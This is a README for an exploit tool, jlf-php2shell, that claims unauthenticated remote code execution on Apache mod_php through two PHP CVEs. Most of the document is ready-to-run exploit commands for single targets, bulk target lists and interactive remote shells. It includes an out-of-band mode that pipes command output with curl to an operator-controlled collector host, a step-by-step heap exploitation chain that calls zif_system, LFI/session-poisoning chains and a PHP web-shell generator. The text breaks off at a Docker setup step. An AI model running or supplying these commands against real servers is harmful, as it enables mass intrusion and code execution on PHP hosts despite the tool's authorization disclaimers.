# jlf-php2shell

**AI Found It. AI Proves It. AI Helps Close It.**
*From AI-assisted discovery to verified proof and client-ready remediation.*

Author: **Jake / [jakelo.ai](https://jakelo.ai)** | Version: **0.2.2** | License: **MIT** | Runtime: **Python 3.9+ standard library only (zero pip dependencies)**

`jlf-php2shell` is an authorized security-testing tool for **PHP2Shell** (**CVE-2026-109618** and **CVE-2026-109619**, advisories `GHSA-w8hw-w9fx-j79w` and `GHSA-6wmf-4rv5-p3rp`).

Its default `exploit` chain, **`modphp-oom`**, exploits the PHP engine OOM bailout and cross-request stale session state bugs over pure HTTP: it leaks `libphp.so` addresses via `Set-Cookie` and executes OS commands via `zif_system`. On the calibrated profile it runs on stock PHP settings (`memory_limit=128M`, `display_errors=Off`, `session.upload_progress.cleanup=On`) and requires **no application LFI, no `session_start()`, and no authentication**.

No simulated output, no fake PoC banners, and no built-in demo website. When `rce_confirmed=True` is reported, the target executed your command and the selected proof channel verified the result. Blind timing mode never reports `rce_confirmed=True`.

---

## Table of Contents

1. [1. Supported Target Scope and Honesty Boundaries](#1-supported-target-scope-and-honesty-boundaries)
2. [2. Chain and Mode Comparison](#2-chain-and-mode-comparison)
3. [3. Installation and Startup Disclaimer](#3-installation-and-startup-disclaimer)
4. [4. Command Reference: Single Target (exploit)](#4-command-reference-single-target-exploit)
5. [5. Command Reference: Proof Readback Modes (--proof-mode)](#5-command-reference-proof-readback-modes---proof-mode)
6. [6. Command Reference: shell Interactive and Batch Sessions](#6-command-reference-shell-interactive-and-batch-sessions)
7. [7. Command Reference: Bulk Lists, Multiple -u, and Batch Re-entry](#7-command-reference-bulk-lists-multiple--u-and-batch-re-entry)
8. [8. Command Reference: scan and confirm (Safe / Non-CVE Proof)](#8-command-reference-scan-and-confirm-safe--non-cve-proof)
9. [9. Command Reference: Legacy Non-CVE Chains (session-lfi, handler-mismatch)](#9-command-reference-legacy-non-cve-chains-session-lfi-handler-mismatch)
10. [10. Command Reference: offsets, Profiles, chains, shell-gen, Reports and Scope](#10-command-reference-offsets-profiles-chains-shell-gen-reports-and-scope)
11. [11. How modphp-oom Works (4 Phases, Worker Pinning, Timing)](#11-how-modphp-oom-works-4-phases-worker-pinning-timing)
12. [12. Independent Docker Reproduction and Test Suites](#12-independent-docker-reproduction-and-test-suites)
13. [13. Exit Codes and Result Status Guide](#13-exit-codes-and-result-status-guide)
14. [14. Troubleshooting Cheat Table](#14-troubleshooting-cheat-table)
15. [15. Background on PHP2Shell Discovery, Slogan and Credits](#15-background-on-php2shell-discovery-slogan-and-credits)

---

## 1. Supported Target Scope and Honesty Boundaries

### Supported out-of-the-box RCE profile
`modphp-oom` has **one built-in, fully calibrated profile** named `official-8.4.26-apache-trixie-amd64`. It is live-verified on:

- Official Docker image **`php:8.4.26-apache`** (manifest list `sha256:60111400ff77bdc44fa79b4f072afe49a42abba71e0846ad496be4761dc9c11a`), Debian `trixie`, `x86_64`/`amd64`.
- `libphp.so` SHA-256: `51663cf883b1223436d4c99f31dd0225735ea5573665e4242621eee7f4ee679c` (GNU Build ID `a534a5c4a890b378ef6c227590627d531eafa8ce`; `zval_ptr_dtor = 0x65EB60`, `zif_system = 0x465370`).
- Apache HTTPD 2.4 with **`mpm_prefork` + `mod_php`** (`apache2handler` SAPI), tested on both `MaxRequestWorkers=150` (stock Apache defaults, including official `StartServers 5` ramp-up and `mod_reqtimeout`) and `--workers 1` single-worker setups.
- Stock `php.ini-production` copied to `php.ini`: `memory_limit = 128M`, `display_errors = Off`, `session.upload_progress.enabled = On`, `session.upload_progress.cleanup = On`.
- Target URL must be a **real URL that executes PHP via `mod_php`** (for example an existing `index.php`). Bare `IP:port` defaults to `/` (works when `DirectoryIndex index.php` resolves to PHP).

### Honest non-support labels (do not overclaim to clients)
- **Affected by the CVEs != supported by this tool.** CVE-2026-109618 / CVE-2026-109619 affect a wide PHP range (upstream fix floors `8.2.35`, `8.3.36`, `8.4.27`, `8.5.12`; EOL branches `5.4`-`8.1` unpatched upstream; distro backports vary). Only the calibrated profile above is marked **supported/verified**. Every other PHP build, distro package, `memory_limit`, or architecture is **affected by the CVEs but unsupported/unverified profile** and fails closed with `PREREQ_NOT_MET` (`rce_confirmed=False`).
- **SAPI scope:** `modphp-oom` targets **Apache `mod_php` prefork only**. It is NOT for PHP-FPM (`fpm-fcgi`) or PHP's built-in server (`cli-server`); those fail closed.
- **Not a proxy-rotating mass attacker:** raw-socket OOM POSTs connect directly to the resolved target IP and ignore `--proxy`.
- **Disruption warning:** A1/A2 cause deliberate worker OOM bailouts and B2 can segfault the worker *after* firing the command. Apache respawns workers. Never run on unpatched production without written authorization and client awareness.
- **Command carrier limit:** max **200 bytes total** for the wrapped command (inner command is roughly ~100 bytes in `oob` mode and ~130-150 bytes in `web` mode depending on `--web-dir` and `--callback-url` lengths). Over-limit commands fail cleanly with `ValueError`.

---

## 2. Chain and Mode Comparison

| Mode / chain | What it actually proves or does | Prerequisites | Is it the CVE? |
| --- | --- | --- | --- |
| `exploit` (default `--chain modphp-oom`) | Real OS command execution via `zif_system`; verified via `web` HTTP fetch + `rm -f` recheck or `oob` HTTP collector POST. Blind mode is timing-only and never sets `rce_confirmed=True`. | Calibrated `mod_php` prefork profile, `upload_progress=On`, reachable PHP-handled URL. No LFI needed. | **Yes (CVE-2026-109618 + 109619 pair)** |
| `shell` | Interactive `jlf-rce>` prompt or non-interactive `-c` sequence over `modphp-oom` on **one target URL** per run. No persistent backdoor. | Same as `modphp-oom`. | **Yes (via `modphp-oom`)** |
| `scan` | Safe version banner vs fix-floor checks, session surface signals, link/form endpoint discovery. `--active-oom` adds opt-in bounded memory probes. | None special. | Triage only (not RCE proof) |
| `confirm` | Harmless PHP `echo` random nonce proof. Runs ZERO OS commands and ZERO OOM. | Classic session poisoning prereqs: `cleanup=Off` + app LFI + session path. | **No** (classic session behavior) |
| `exploit --chain session-lfi` | OS command execution via classic session poisoning + LFI, with verified session-file self-unlink by default. | `cleanup=Off` + app LFI. Works even on patched PHP. | **No** (explicit only) |
| `exploit --chain handler-mismatch` | Experimental session serializer mismatch gadget plugin; confirmed only when `--expect-marker` is fetched from `--proof-url`. | Explicit POP `--gadget` and `--proof-url`. | **No** (experimental) |
| `shell-gen` | Generates a local password-protected, command-whitelisted, TTL-expiring PHP proof file on **your own machine**. NEVER uploads. | Operator handles authorized manual placement/removal. | N/A (local generator) |
| `offsets` | Extracts `zval_ptr_dtor` / `zif_system` symbol offsets from ELF `libphp.so` (even stripped) or debuginfod Build ID, optionally emitting a profile JSON template. | `libphp.so` binary or Build ID + internet to debuginfod. | Helper only (offsets != heap calibration) |

---

## 3. Installation and Startup Disclaimer

### Run directly from the unzipped folder (recommended on Kali - zero pip install, avoids PEP 668 externally-managed errors)

```bash
unzip jlf-php2shell.zip
cd jlf-php2shell
python3 -m jlf_php2shell --version
```

All commands below use `python3 -m jlf_php2shell ...` and work from the repo root. If you install with pip (or `pipx`), you can use `jlf-php2shell ...` instead (the command arguments are identical).

### Optional: install into a Python venv or pipx

```bash
python3 -m venv .venv
.venv/bin/pip install .
.venv/bin/jlf-php2shell --help
```

### Startup disclaimer (once only, no tokens, no runtime prompts)

- **First run interactively:** full warning banner prints, then asks `Agree to the disclaimer above and start using jlf-php2shell? [y/N]:`. Type `y` or `yes` on a real terminal (TTY). Consent is saved once to `~/.config/jlf-php2shell/consent.json` (respects `JLF_CONFIG_DIR` or `XDG_CONFIG_HOME`).
- **First run non-interactively / scripted:** pass `--yes` (alias `--accept-terms`) ONCE. Saved consent means **all future runs need neither `--yes` nor any prompt** - just a single short warning line on stderr.
- **Never accepted / declined:** exits with code `3` **before sending any target traffic**.
- **Commands that need NO consent and send NO target traffic:** `--help`, `--version`, and `examples`. Use these to read documentation immediately:

```bash
python3 -m jlf_php2shell --help
python3 -m jlf_php2shell examples
python3 -m jlf_php2shell exploit --help
```

---

## 4. Command Reference: Single Target (`exploit`)

Replace example hosts/IPs/ports/paths with your authorized target values. `--allow-private` is required whenever target resolves to `127.x`, `10.x`, `172.16-31.x`, or `192.168.x`. Always quote URLs containing `?` or `&` in bash.

### 4.1 Input formats (bare IP, IP:port, URLs, subpaths, query strings)

```bash
# Bare IP only (defaults to HTTP port 80 on /, tries HTTPS fallback via runner scheme probe)
python3 -m jlf_php2shell exploit -u 192.168.1.50 --allow-private -c 'id' --proof-mode oob --callback-url http://192.168.1.5/cb

# Bare IP:port (HTTP first, HTTPS fallback; defaults to path /)
python3 -m jlf_php2shell exploit -u 192.168.1.50:8080 --allow-private -c 'id' --proof-mode web --web-dir /var/www/html/out --fetch-base http://192.168.1.50:8080/out

# Full URL with explicit PHP script path (recommended for precision)
python3 -m jlf_php2shell exploit -u http://192.168.1.50:8080/index.php --allow-private -c 'id' --proof-mode web --web-dir /var/www/html/out --fetch-base http://192.168.1.50:8080/out

# Domain root over HTTPS (resolves via DNS to public IP, no --allow-private needed unless it resolves private)
python3 -m jlf_php2shell exploit -u https://client.example.com/index.php -c 'id' --proof-mode web --web-dir /var/www/html/out --fetch-base https://client.example.com/out

# Custom subpath PHP endpoint (WordPress login, admin panel, etc.)
python3 -m jlf_php2shell exploit -u https://client.example.com/wp-login.php -c 'id' --proof-mode web --web-dir /var/www/html/wp-content/uploads --fetch-base https://client.example.com/wp-content/uploads

# Endpoint that needs a query string route (preserved on A1/B1/A2/B2; A1 merges extra params with &)
python3 -m jlf_php2shell exploit -u 'http://192.168.1.50:8080/index.php?route=upload' --allow-private -c 'id' --proof-mode web --web-dir /var/www/html/out --fetch-base http://192.168.1.50:8080/out

# HTTPS on non-standard port 8443 with self-signed certificate (-k) and single-worker pool (--workers 1)
python3 -m jlf_php2shell exploit -u https://192.168.1.50:8443/index.php --allow-private -k --workers 1 -c 'id' --proof-mode oob --oob-bind 0.0.0.0 --callback-url http://192.168.1.5/cb
```

### 4.2 Single-target command and timing controls

```bash
# Default command is 'id' when -c is omitted
python3 -m jlf_php2shell exploit -u http://127.0.0.1:8080/index.php --allow-private --proof-mode oob

# Multiple shell statements inside one -c string (wrapped safely with { ...; })
python3 -m jlf_php2shell exploit -u http://127.0.0.1:8080/index.php --allow-private -c 'id; hostname; uname -a' --proof-mode oob

# Single-worker prefork server (no holders opened when --workers 1)
python3 -m jlf_php2shell exploit -u http://127.0.0.1:8080/index.php --allow-private --workers 1 -c 'id' --proof-mode oob

# Custom worker-settle time (default 0 = auto: 12s for pools >=50 holders so Apache StartServers=5 finishes spawning)
python3 -m jlf_php2shell exploit -u http://127.0.0.1:8080/index.php --allow-private --hold-settle-s 15 -c 'id' --proof-mode oob

# Increase deadline and request budget on slow / heavily loaded hosts
python3 -m jlf_php2shell exploit -u https://client.example.com/index.php -c 'id' --proof-mode web --web-dir /var/www/html/out --fetch-base https://client.example.com/out --deadline 300 --max-requests 1500 --timeout 30
```

---

## 5. Command Reference: Proof Readback Modes (`--proof-mode`)

B2 triggers `zif_system` during request-shutdown destructor handling (B2's HTTP response itself is usually empty). Therefore command execution must be proven via a readback channel:

| Mode | How command output is proven | Files left on target | `rce_confirmed` on success |
| --- | --- | --- | --- |
| `web` | Runs `{ <cmd>; } > <web_dir>/jlf_<hex>.txt 2>&1`, HTTP GETs mapped URL, runs `rm -f` via RCE, re-GETs to confirm removal (404 or content change). | Temporarily 1 file per command, auto-removed & verified. If removal fails, residual path is reported and exit is `1`. | `True` |
| `oob` | Runs `{ <cmd>; } 2>&1\|curl -s -m 12 --data-binary @- <collector>/<token>`; built-in local HTTP collector receives stdout POST on random token path. | **Zero files** created on target. | `True` |
| `blind` | Multi-sample timing oracle: 3 control `true` runs + 5 sleep runs; requires >=4/5 sleep runs over threshold and median shift. **No stdout readback.** | No proof file (output sent to `/dev/null`). | **Always `False`** (`status=LIKELY_EXECUTED`) |
| `auto` (default) | `web` if `--web-dir` or `--fetch-url` set; else `oob` if target resolves to loopback; else `blind`. | Depends on resolved mode. | Depends on resolved mode |

### Copy-paste examples for each proof mode

```bash
# WEB mode on local loopback Docker target (container cannot use host loopback for collector, so web mode is safest)
python3 -m jlf_php2shell exploit -u http://127.0.0.1:18126/index.php --allow-private -c 'id' --proof-mode web --web-dir /var/www/html/out --fetch-base http://127.0.0.1:18126/out

# WEB mode on remote HTTPS target (target user www-data must be able to write /var/www/html/uploads)
python3 -m jlf_php2shell exploit -u https://client.example.com/index.php -c 'id' --proof-mode web --web-dir /var/www/html/uploads --fetch-base https://client.example.com/uploads

# OOB mode on loopback target (auto-resolves to random free local port and 127.0.0.1 callback)
python3 -m jlf_php2shell exploit -u http://127.0.0.1:8080/index.php --allow-private -c 'id' --proof-mode oob

# OOB mode on remote target with built-in collector bound on all interfaces and callback pointing to your operator IP
python3 -m jlf_php2shell exploit -u http://203.0.113.10:8080/index.php -c 'id' --proof-mode oob --oob-bind 0.0.0.0 --callback-url http://198.51.100.20/cb

# OOB mode with a FIXED collector port (for firewall allowlists / port forwarding; use on single target or --threads 1)
python3 -m jlf_php2shell exploit -u http://203.0.113.10:8080/index.php -c 'id' --proof-mode oob --oob-bind 0.0.0.0 --oob-port 18999 --callback-url http://198.51.100.20/cb

# OOB mode behind an external reverse proxy / NAT port-forward (explicit port in --callback-url is preserved as-is)
python3 -m jlf_php2shell exploit -u http://203.0.113.10:8080/index.php -c 'id' --proof-mode oob --oob-bind 0.0.0.0 --oob-port 18999 --callback-url http://198.51.100.20:8888/cb

# BLIND timing-only mode (returns status=LIKELY_EXECUTED, rce_confirmed=False, exits 1 BY DESIGN - not a crash)
python3 -m jlf_php2shell exploit -u https://client.example.com/index.php -c 'id' --proof-mode blind --sleep-s 5
```

> **Docker network namespace reminder:** inside a container `127.0.0.1` is the container itself. If target and collector are in different namespaces, use `web` mode or point `--callback-url` to a host IP reachable from inside the container, with `--oob-bind 0.0.0.0`.
>
> **Short commands in OOB mode:** `curl` wrapper consumes part of the 200-byte carrier budget. Keep inner commands around ~100 bytes or less in `oob` mode (tool prints exact allowed inner length if exceeded).

---

## 6. Command Reference: `shell` Interactive and Batch Sessions

`shell` runs real `modphp-oom` commands on **ONE target URL** (no `-f` bulk flag on `shell`). It leaks addresses ONCE during `open()` (~14s on stock 150-worker Apache due to `12s` worker settle + A1/B1 leak), then runs commands over the pinned worker (~4s per command). No persistent webshell or reverse-shell daemon is planted.

### 6.1 Interactive mode (omit `-c` and `--json`)

```bash
# Interactive shell on loopback target (default auto picks oob collector)
python3 -m jlf_php2shell shell -u 127.0.0.1:8080/index.php --allow-private

# Interactive shell on loopback target using web mode (clean temp file after every command)
python3 -m jlf_php2shell shell -u http://127.0.0.1:8080/index.php --allow-private --proof-mode web --web-dir /var/www/html/out --fetch-base http://127.0.0.1:8080/out

# Interactive shell on remote target via web proof (recommended for remote interactive use)
python3 -m jlf_php2shell shell -u https://client.example.com/index.php --proof-mode web --web-dir /var/www/html/uploads --fetch-base https://client.example.com/uploads

# Interactive shell on remote target via OOB collector reaching your machine
python3 -m jlf_php2shell shell -u http://203.0.113.10:8080/index.php --proof-mode oob --oob-bind 0.0.0.0 --callback-url http://198.51.100.20/cb
```

At the `jlf-rce>` prompt type commands; `exit`, `quit`, or Ctrl+D closes holders and listeners cleanly. If any `web` temp file could not be verified removed, the shell prints the residual path and exits `1`.

### 6.2 Non-interactive batch mode (`-c` repeatable or `--json`)

`--json` prints **newline-delimited JSON (NDJSON)**: one JSON object per line per command (not a single JSON array). Exit code is `0` only if ALL commands are `rce_confirmed=True` and no cleanup is unverified.

```bash
# Batch of three commands with NDJSON output
python3 -m jlf_php2shell shell -u 127.0.0.1:8080/index.php --allow-private -c 'id' -c 'uname -a' -c 'cat /etc/hostname' --json

# Batch on remote target with web proof and verified cleanup per command
python3 -m jlf_php2shell shell -u https://client.example.com/index.php --proof-mode web --web-dir /var/www/html/uploads --fetch-base https://client.example.com/uploads -c 'id' -c 'pwd' -c 'ls -la' --json

# Batch on single-worker server via OOB
python3 -m jlf_php2shell shell -u http://192.168.1.50:8080/index.php --allow-private --workers 1 -c 'id' --proof-mode oob --callback-url http://192.168.1.5/cb --json
```

Honest shell semantics: commands run one-by-one via `zif_system`; `cd /tmp` or `export X=1` in one command does not persist to the next. Combine with `cd /tmp && pwd` inside one `-c` string. Worker may respawn between commands, but prefork fork inheritance keeps leaked addresses valid.

---

## 7. Command Reference: Bulk Lists, Multiple `-u`, and Batch Re-entry

`exploit` supports `-f` (repeatable) and `-u` (repeatable), mixed together. Lines in `-f` files may mix bare `IP`, `IP:port`, hostnames, full URLs, blank lines, and `#` comments. Inputs are normalized and duplicates removed (e.g. `192.168.1.50:8080` and `http://192.168.1.50:8080/` count once).

`--threads N` (range `1..8`, default `1`) controls **parallel targets (by URL, not by IP)**. On the same server, multiple different paths run concurrently would fight over its Apache workers - keep `--threads 1` for multiple URLs on the same host, and use `--threads 4` only across distinct hosts.

### 7.1 Multiple `-u` flags

```bash
# Two specific target URLs on different hosts (parallel --threads 2)
python3 -m jlf_php2shell exploit -u http://10.0.0.11:8080/index.php -u http://10.0.0.12:8080/index.php --allow-private --threads 2 -c 'id' --proof-mode web --web-dir /var/www/html/out --fetch-base http://placeholder/out

# Multiple -u flags mixing bare IP:port and full URL
python3 -m jlf_php2shell exploit -u 192.168.1.50:8080 -u http://192.168.1.51:8080/admin/login.php --allow-private --threads 2 -c 'id' --proof-mode oob --oob-bind 0.0.0.0 --callback-url http://192.168.1.5/cb
```

### 7.2 Bulk list files (`-f`) - URL lists, IP:port lists, mixed lists

Example `targets.txt` (plain text, one entry per line - comments and blank lines ignored):
```text
# client written authorization scope - 2026 engagement
192.168.1.50:8080
http://192.168.1.51:8080/index.php
http://192.168.1.52/admin/login.php
https://client.example.com/index.php
```

Example `ipports.txt` (pure `IP:port` lines):
```text
10.0.0.11:8080
10.0.0.12:8080
10.0.0.13:8443
```

```bash
# Bulk list of URLs or mixed IP:port + URLs (sequential default --threads 1, safest for shared hosts)
python3 -m jlf_php2shell exploit -f targets.txt -c 'id' --proof-mode web --web-dir /var/www/html/out --fetch-base http://placeholder/out --json-out batch.json --html-out batch.html

# Bulk list of private/loopback IP:port entries (must pass --allow-private)
python3 -m jlf_php2shell exploit -f ipports.txt --allow-private -c 'id' --threads 4 --proof-mode oob --oob-bind 0.0.0.0 --callback-url http://192.168.1.5/cb --json-out batch_ip.json --csv-out batch_ip.csv

# Multiple -f files combined with -u flags and --threads 3 across distinct hosts
python3 -m jlf_php2shell exploit -u http://10.0.0.20:8080/index.php -f urls_a.txt -f ipports.txt --allow-private --threads 3 -c 'id' --proof-mode oob --callback-url http://192.168.1.5/cb

# Pipe a list from stdin using -f - (supports cat, sort, uniq, grep pipelines)
cat targets.txt | python3 -m jlf_php2shell exploit -f - --allow-private -c 'id' --threads 2 --proof-mode oob --callback-url http://192.168.1.5/cb --json-out piped.json

# PowerShell pipeline on Windows (example)
# Get-Content targets.txt | python3 -m jlf_php2shell exploit -f - --allow-private -c 'id' --proof-mode oob --callback-url http://192.168.1.5/cb
```

Note on bulk `web` mode: `--web-dir` is a single target-side absolute path shared by all listed targets, and `--fetch-base` path component is fetched on each target's own origin. Use `web` in bulk only when all listed hosts share the same web directory layout and URL path mapping; otherwise use `oob` or group hosts by layout.

### 7.3 Going from a mass-run result list to an interactive `shell` on one hit

After a batch run with `--json-out batch.json`, filter only `rce_confirmed=True` targets and pick one to re-enter interactively (re-runs the CVE cleanly; nothing was left planted on target):

```bash
python3 -c "import json; d=json.load(open('batch.json')); ok=[r['target'] for r in d['results'] if r.get('rce_confirmed')]; open('confirmed_urls.txt','w').write('\n'.join(ok)+'\n'); print('confirmed:', len(ok))"
```

Then take one URL from `confirmed_urls.txt` (e.g. the first line) and pass it to `shell` with the proof settings that worked:

```bash
python3 -m jlf_php2shell shell -u "$(head -n 1 confirmed_urls.txt)" --proof-mode web --web-dir /var/www/html/out --fetch-base http://placeholder/out
```

---

## 8. Command Reference: `scan` and `confirm` (Safe / Non-CVE Proof)

### 8.1 `scan` (safe triage, zero exploit by default, automatic link/form discovery)

`scan` does automatic endpoint/link/form discovery (default max `--discovery-max 30` endpoints, `--discovery-posts 8` POST probes) unless `--no-discovery` is given.

```bash
# Single domain scan with HTML + JSON reports
python3 -m jlf_php2shell scan -u https://client.example.com --html-out scan.html --json-out scan.json

# Bare IP:port on private network
python3 -m jlf_php2shell scan -u 192.168.1.50:8080 --allow-private

# Bulk URL list with threads, resume cache and reports
python3 -m jlf_php2shell scan -f urls.txt --threads 20 --resume --db scan-cache.sqlite3 --html-out scan.html --csv-out scan.csv

# Session cookie marker check
python3 -m jlf_php2shell scan -u https://client.example.com --session-marker-check

# Opt-in active OOM differential scan (CAN crash PHP workers on vulnerable hosts - authorized targets only)
python3 -m jlf_php2shell scan -u https://client.example.com --active-oom --oom-mb 4

# Through Burp Suite / local HTTP proxy (works on scan and session-lfi; raw-socket modphp-oom OOM POSTs ignore --proxy)
python3 -m jlf_php2shell scan -u https://client.example.com --proxy http://127.0.0.1:8080 -k --user-agent 'Mozilla/5.0' --header 'X-Audit: authorized'
```

### 8.2 `confirm` (harmless Chain A PHP echo nonce proof; NO OS commands, NO OOM, NOT the CVE)

`confirm` proves PHP code execution via `session.upload_progress` filename poisoning + application LFI. It requires `session.upload_progress.cleanup=Off` (non-default) and an LFI sink. On `cleanup=On` it honestly exits `1` with `PREREQ_NOT_MET`.

```bash
# Auto-discover LFI and writer endpoints on a target page
python3 -m jlf_php2shell confirm -u http://192.168.1.50:8080/view.php --allow-private

# Specify LFI query parameter on target URL
python3 -m jlf_php2shell confirm -u https://legacy.example.com/view.php --lfi-param page

# Explicit LFI template with {path} placeholder and candidate session save_path directories
python3 -m jlf_php2shell confirm -u https://legacy.example.com/ --lfi-url 'https://legacy.example.com/view.php?page={path}' --session-dir /var/lib/php/sessions --session-dir /tmp

# Specify non-session upload writer URL plus LFI param, save HTML report
python3 -m jlf_php2shell confirm -u http://192.168.1.50:8080/ --allow-private --upload-url http://192.168.1.50:8080/upload.php --lfi-param page --html-out confirm.html
```

---

## 9. Command Reference: Legacy Non-CVE Chains (`session-lfi`, `handler-mismatch`)

These chains are **never the default**. They do NOT bypass the CVE-2026-109618/109619 patch floor - `session-lfi` works even on fully patched PHP if `cleanup=Off` and LFI exist. `session-lfi` auto-discovers endpoints/LFI parameters when `--lfi-url` and `--lfi-param` are omitted (unless `--no-discovery`).

```bash
# Explicit session-lfi with automatic endpoint and LFI discovery (zero manual hints)
python3 -m jlf_php2shell exploit -u http://192.168.1.50:8080/view.php --allow-private --chain session-lfi -c 'id' --json

# Explicit session-lfi with LFI query param and custom session save directories
python3 -m jlf_php2shell exploit -u https://legacy.example.com/view.php --chain session-lfi --lfi-param page --session-dir /var/lib/php/sessions --session-dir /tmp -c 'id; uname -a'

# Explicit session-lfi with custom LFI template and session-lfi writer URL
python3 -m jlf_php2shell exploit -u https://legacy.example.com/ --chain session-lfi --lfi-url 'https://legacy.example.com/view.php?page={path}' --upload-url https://legacy.example.com/upload.php -c 'id' --html-out lfi-report.html

# Disable session-file self-unlink cleanup (NOT recommended; default is verified self-unlink cleanup)
python3 -m jlf_php2shell exploit -u http://192.168.1.50:8080/view.php --allow-private --chain session-lfi --lfi-param page -c 'id' --no-cleanup

# handler-mismatch plugin (requires explicit serialized POP gadget with {nonce} and a verification URL)
python3 -m jlf_php2shell exploit -u https://app.example.com/index.php --chain handler-mismatch --gadget 'O:8:"Custom":0:{}' --proof-url https://app.example.com/verify --expect-marker NONCE --json
```

---

## 10. Command Reference: `offsets`, Profiles, `chains`, `shell-gen`, Reports and Scope

### 10.1 `offsets` and custom calibrated profiles (`--profile-file`)

`offsets` extracts `zval_ptr_dtor` and `zif_system` from ELF symbol tables or (when stripped) the internal handler table signature (`zif_system` adjacent to `zif_passthru`).

```bash
# Print offsets JSON from a local libphp.so file (works on stripped binaries)
python3 -m jlf_php2shell offsets --libphp /tmp/libphp.so

# Fetch unstripped debuginfo via GNU Build ID from debuginfod
python3 -m jlf_php2shell offsets --build-id a534a5c4a890b378ef6c227590627d531eafa8ce

# Emit a custom profile JSON template pre-filled with extracted offsets and default 128M geometry
python3 -m jlf_php2shell offsets --build-id a534a5c4a890b378ef6c227590627d531eafa8ce --emit-profile my-8.4 --php-version 8.4.26 --out profile.json

# Use custom calibrated profile JSON with exploit (profile object or {"profiles": {"name": {...}}})
python3 -m jlf_php2shell exploit -u https://client.example.com/index.php --profile my-8.4 --profile-file profile.json -c 'id' --proof-mode web --web-dir /var/www/html/out --fetch-base https://client.example.com/out

# Use custom profile with shell
python3 -m jlf_php2shell shell -u http://192.168.1.50:8080/index.php --allow-private --profile my-8.4 --profile-file profile.json
```

**Honesty note on `offsets`:** symbol offsets alone are NOT enough for RCE. `--emit-profile` fills `dtor_offset`/`zif_offset` and inherits `8.4.26` 128M geometry defaults (`s_off`, `leak_spec`, `fake_len`, `delta_min`/`delta_max`) with a `calibration_note` field. You must still calibrate heap geometry on the target build and `memory_limit`. Mismatched profiles fail closed (`PREREQ_NOT_MET`).

### 10.2 `chains` (inspect built-in chain plugins)

```bash
python3 -m jlf_php2shell chains --yes
```

Prints a JSON array of built-in chains (`modphp-oom`, `session-lfi`, `handler-mismatch`) and their prerequisites. There is no `lab` subcommand or lab chain.

### 10.3 `shell-gen` (LOCAL password-protected PHP proof file generator - never uploads)

Generates a PHP file on **your own machine** protected by PBKDF2-HMAC-SHA256 password hash (260,000 iterations), an exact command whitelist, and a server-side TTL. Use only under written authorization if you manually place it on a target, and remove it afterward yourself (it is separate from `shell`).

```bash
# Generate local file with fixed password, command whitelist and 4-hour expiry
python3 -m jlf_php2shell shell-gen -o proof_local.php --password 'LongRandomPass123!' --allow-command id --allow-command 'uname -a' --ttl-hours 4

# Generate without --password in an interactive terminal (hidden getpass prompt) and custom author label
python3 -m jlf_php2shell shell-gen -o proof_local.php --ttl-hours 12 --author 'jakelo.ai' --yes
```

### 10.4 Output formats, reports, audit log, SQLite DB and `--scope` allowlist

- `--json` prints full run JSON on stdout. Keep `--yes` set (or consent pre-saved) for clean scripted stdout. For `shell`, `--json` outputs NDJSON lines.
- `--json-out FILE`, `--csv-out FILE`, `--html-out FILE` write standalone JSON, CSV, and client-ready HTML remediation reports (HTML contains evidence, cleanup state, and remediation steps including fix floors).
- `--db FILE` sets SQLite run ledger path (default `./jlf-php2shell.sqlite3` created in current working directory). Pass `--db /tmp/jlf-runs.sqlite3` to keep your project folder clean.
- `--audit-log events.jsonl` appends structured JSONL audit events (no audit file is created unless you pass the flag).
- `--scope` is **purely optional** (never required) to restrict targets to an explicit allowlist:
  - JSON file: keys `allow` (list of domains/wildcards/IPs/CIDRs), `allow_private` (boolean), `note`. See `scope.example.json` in repo root.
  - Plain `.txt` file: one rule per line (domains, `*.example.com`, IPs, CIDRs), `#` comments supported.

```bash
# Full report bundle with custom SQLite path and JSONL audit log
python3 -m jlf_php2shell exploit -u https://client.example.com/index.php -c 'id' --proof-mode web --web-dir /var/www/html/out --fetch-base https://client.example.com/out --json-out run.json --csv-out run.csv --html-out client-report.html --db /tmp/jlf-runs.sqlite3 --audit-log audit.jsonl

# Run restricted to an optional scope allowlist file
python3 -m jlf_php2shell scan -f urls.txt --scope scope.example.json --html-out scoped-scan.html
```

---

## 11. How `modphp-oom` Works (4 Phases, Worker Pinning, Timing)

All four phases POST over **pure HTTP** to the exact target path (+ preserved query) you supply. No application code on the target page is needed (`<?php echo "OK\n"; ?>` is enough).

1. **A1 (chunked multipart OOM):** ~1.06 MB chunked multipart body with deeply nested fields and allocation pressure causes OOM inside pre-RINIT `session.upload_progress` handling. `zend_bailout` longjmps before clean state reset, leaving `PS(id)` dangling in a surviving worker. Chunked encoding avoids `post_max_size` Content-Length pre-rejection.
2. **B1 (chunked OOB infoleak):** ~33 MB chunked multipart body sprays fake `zend_string` headers (`fake_len = 0xC8000`) to reclaim the freed chunk. Out-of-bounds session ID read returns heap bytes in `Set-Cookie: PHPSESSID`. `parse_cookie_leak` extracts `libphp_base = most_common_ptr - dtor_offset` and 2 MiB-aligned main-chunk bucket candidates (sorted by pointer-count proximity to fingerprint `87`, filtered by `lib - main` delta window).
3. **A2 (cheap OOM):** normal Content-Length POST (~279 KB) with nested empty file fields OOMs cheaply, leaving `PS(http_session_vars)` dangling.
4. **B2 (destructor dispatch):** sprays fake `zend_reference` slots pointing to `S = main_base + s_off` and a 384-byte fake `zend_array` carrier whose `pDestructor = zif_system` and fake `execute_data` carries `command`. At request shutdown the destructor calls `zif_system(command)`.

### Worker pinning & session timing on stock Apache (important expectation setting)
- When `workers > 1` (`--workers`, default `150`), `ModPhpOomShell` opens `workers - 1` partial-body TCP holder connections to occupy the other Apache prefork workers so chain requests land on one worker.
- **Stock Apache `mod_reqtimeout` (`body=10,minrate=500`) kills idle holders after ~10s.** Since `0.2.2`, a background trickle thread streams `2048` bytes/sec per holder on a `10MB` Content-Length so holders stay alive throughout `shell` sessions.
- **Stock Apache `StartServers 5` spawns workers gradually** (takes ~10s for all 150 workers to spawn and accept all holders). Default auto-settle is therefore **`12s`** once per session before A1 starts (override via `--hold-settle-s`).
- Result: `shell` session open takes **~14s once**, then each command runs in **~4s**. Single `exploit` on one target typically takes **~18s**. All holders, trickle threads, and local OOB listeners are closed on exit (including error/interrupt paths).

---

## 12. Independent Docker Reproduction and Test Suites

### Verify real RCE yourself with Docker in ~1 minute
Official `php:*-apache` images ship an **EMPTY `/var/www/html`** (no `index.php`). Always mount a docroot directory containing `index.php`. This exact flow was independently reproduced on a real Kali VM with Docker producing `6/6 PASSED` and `uid=33(www-data)` output:

```bash
docker rm -f jlf-verify 2>/dev/null || true
rm -rf /tmp/jlf-web
mkdir -p /tmp/jlf-web/out
